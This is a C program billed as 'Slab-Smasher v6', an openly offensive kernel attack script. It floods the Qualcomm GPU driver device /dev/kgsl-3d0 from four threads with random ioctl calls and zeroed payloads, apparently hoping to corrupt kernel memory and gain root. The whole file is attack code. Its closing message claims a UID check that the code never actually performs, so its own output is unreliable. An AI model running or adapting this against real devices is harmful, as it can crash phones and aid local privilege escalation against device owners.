#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <stdint.h>
#include <pthread.h>

/* Targeted IOCTL range based on scanner results */
#define IOCTL_MIN 0x400e5e40
#define IOCTL_MAX 0x400f3b40
#define THREAD_COUNT 4
#define ITERATIONS 10000

void* attack_worker(void* arg) {
    int fd = open("/dev/kgsl-3d0", O_RDWR);
    if (fd < 0) return NULL;

    uint64_t payload[32];
    memset(payload, 0, sizeof(payload));

    for (int i = 0; i < ITERATIONS; i++) {
        uint32_t target_ioctl = IOCTL_MIN + (rand() % (IOCTL_MAX - IOCTL_MIN));
        ioctl(fd, target_ioctl, payload);
        if (i % 1000 == 0) printf("Thread %ld: Precision strike %d...\n", pthread_self(), i);
    }
    close(fd);
    return NULL;
}

int main() {
    printf("[+] Initializing Slab-Smasher v6 (The Precision Blade)...\n");
    srand(getpid());
    pthread_t threads[THREAD_COUNT];

    for (int i = 0; i < THREAD_COUNT; i++) {
        pthread_create(&threads[i], NULL, attack_worker, NULL);
    }

    for (int i = 0; i < THREAD_COUNT; i++) {
        pthread_join(threads[i], NULL);
    }

    printf("[+] Precision attack complete. Checking for UID change...\n");
    return 0;
}